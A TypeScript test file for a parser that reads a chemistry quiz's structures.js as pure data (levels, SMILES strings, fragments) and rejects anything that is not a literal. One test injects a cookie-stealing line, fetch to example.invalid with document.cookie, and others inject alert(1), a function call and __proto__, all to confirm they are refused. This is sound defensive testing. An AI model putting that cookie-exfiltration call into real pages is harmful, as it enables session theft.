import { describe, expect, it } from "vitest";
import { parseDeclarations, parseStructuresFile, StructuresFileError } from "./structuresFile";

/** The head of Mark's structures.js, as his fragment generator writes it. */
const MARK_FILE = `/**
 * =========================================================================
 * NMR Match — Question Bank & Structure-Associated Open-Valency Fragments
 * Updated by NMR Match Fragment Generator
 * =========================================================================
 */
const DEFAULT_PROBLEM_TIME_SEC = 20;
const TIMER_GRACE_PERIOD_SEC = 10;

const LEVELS = [
  {
    title: "Level 1: Foundations & Functional Groups",
    problems: [
      {
        name: "Ethyl Acetate",
        smiles: "CCOC(=O)C",
        hint: "Target: Ester (IHD = 1)",
        timeLimit: 20,
        fragments: [
          { name: "CH3 (1 open valency)", smiles: "C*", formula: "CH3", openValencies: 1 },
          { name: "CO (2 open valencies)", smiles: "C(*)(=O)*", formula: "CO", openValencies: 2 },
       ]
      },
      { name: "2-Butanone", smiles: "CCC(=O)C", hint: "Target: Simple Ketone (IHD = 1)", timeLimit: 20 },
      { name: 'Quoted \\'single\\' name', smiles: 'CCO' } // no hint or time limit
    ]
  },
];
`;

describe("structures.js parser", () => {
  it("reads Mark's file as data", () => {
    const bank = parseStructuresFile(MARK_FILE);
    expect(bank.defaultTimeSec).toBe(20);
    expect(bank.gracePeriodSec).toBe(10);
    expect(bank.levels).toHaveLength(1);
    const [acetate, butanone, ethanol] = bank.levels[0].problems;
    expect(bank.levels[0].title).toBe("Level 1: Foundations & Functional Groups");
    expect(acetate).toMatchObject({ name: "Ethyl Acetate", smiles: "CCOC(=O)C", timeLimit: 20 });
    expect(acetate.fragments).toEqual([{ name: "CH3 (1 open valency)", smiles: "C*" }, { name: "CO (2 open valencies)", smiles: "C(*)(=O)*" }]);
    expect(butanone.fragments).toBeUndefined();
    expect(ethanol).toEqual({ name: "Quoted 'single' name", smiles: "CCO", hint: "", timeLimit: 20 });
  });

  it("parses literals strictly: numbers, booleans, escapes, nesting, trailing commas", () => {
    const values = parseDeclarations(`let A = [1, -2.5, 3e2, .5, true, false, "a\\u00e9\\n", { 'k': [ ], x: {}, }, ]; var B = 'x'`);
    expect(values.get("A")).toEqual([1, -2.5, 300, 0.5, true, false, "aé\n", { k: [], x: {} }]);
    expect(values.get("B")).toBe("x");
    expect([...parseDeclarations("const A = 1\nconst B = [2] // trailing comment").entries()]).toEqual([["A", 1], ["B", [2]]]);
  });

  it("rejects a function call, with its position", () => {
    const malicious = MARK_FILE.replace(`hint: "Target: Simple Ketone (IHD = 1)"`, `hint: fetch("https://example.invalid/?" + document.cookie)`);
    expect(() => parseStructuresFile(malicious)).toThrow(StructuresFileError);
    expect(() => parseStructuresFile(malicious)).toThrow(/line 24, column \d+: unexpected 'fetch': only object, array, string, number and boolean literals/);
  });

  it("rejects statements, expressions and other non-literals", () => {
    const rejects: [string, RegExp][] = [
      [`alert(1); const LEVELS = [];`, /expected a const, let or var declaration, found 'alert'/],
      [`const LEVELS = [{ title: \`x\` }];`, /expected a literal, found '`'/],
      [`const LEVELS = [ (function(){})() ];`, /expected a literal, found '\('/],
      [`const LEVELS = [ 1 + 2 ];`, /expected ',' or '\]', found '\+'/],
      [`const LEVELS = [ x ];`, /unexpected 'x'/],
      [`const LEVELS = [ null ];`, /unexpected 'null'/],
      [`const LEVELS = [ { get title() { return 1 } } ];`, /expected ':', found 'title'/],
      [`const LEVELS = [ { __proto__: {} } ];`, /'__proto__' is not allowed/],
      [`const LEVELS = [ /re/ ];`, /expected a literal, found '\/'/],
      [`const LEVELS = [1]; window.LEVELS = LEVELS;`, /expected a const, let or var declaration, found 'window'/],
      [`const LEVELS = [1] const B = 2`, /expected ';' after the value of LEVELS/],
      [`const LEVELS = ["unterminated];`, /unterminated string/],
      [`const LEVELS = [1]; const LEVELS = [2];`, /declared twice/]
    ];
    for (const [source, message] of rejects) expect(() => parseDeclarations(source), source).toThrow(message);
  });

  it("validates the bank: LEVELS present, problems with readable SMILES and fragments", () => {
    expect(() => parseStructuresFile("const DEFAULT_PROBLEM_TIME_SEC = 20;")).toThrow(/Could not find a non-empty LEVELS array/);
    expect(() => parseStructuresFile(`const LEVELS = [{ title: "L", problems: [] }];`)).toThrow(/problems must be a non-empty array/);
    expect(() => parseStructuresFile(`const LEVELS = [{ title: "L", problems: [{ name: "x" }] }];`)).toThrow(/smiles must be a non-empty string/);
    expect(() => parseStructuresFile(`const LEVELS = [{ title: "L", problems: [{ name: "x", smiles: "C1CC" }] }];`)).toThrow(/cannot be read/);
    expect(() => parseStructuresFile(`const LEVELS = [{ title: "L", problems: [{ name: "x", smiles: "CC", fragments: [{ smiles: "C(*" }] }] }];`))
      .toThrow(/fragments\[0\] SMILES C\(\* cannot be read/);
    expect(() => parseStructuresFile(`const LEVELS = [{ title: "L", problems: [{ name: "x", smiles: "CC", timeLimit: -3 }] }];`)).toThrow(/timeLimit must be a positive number/);
  });
});
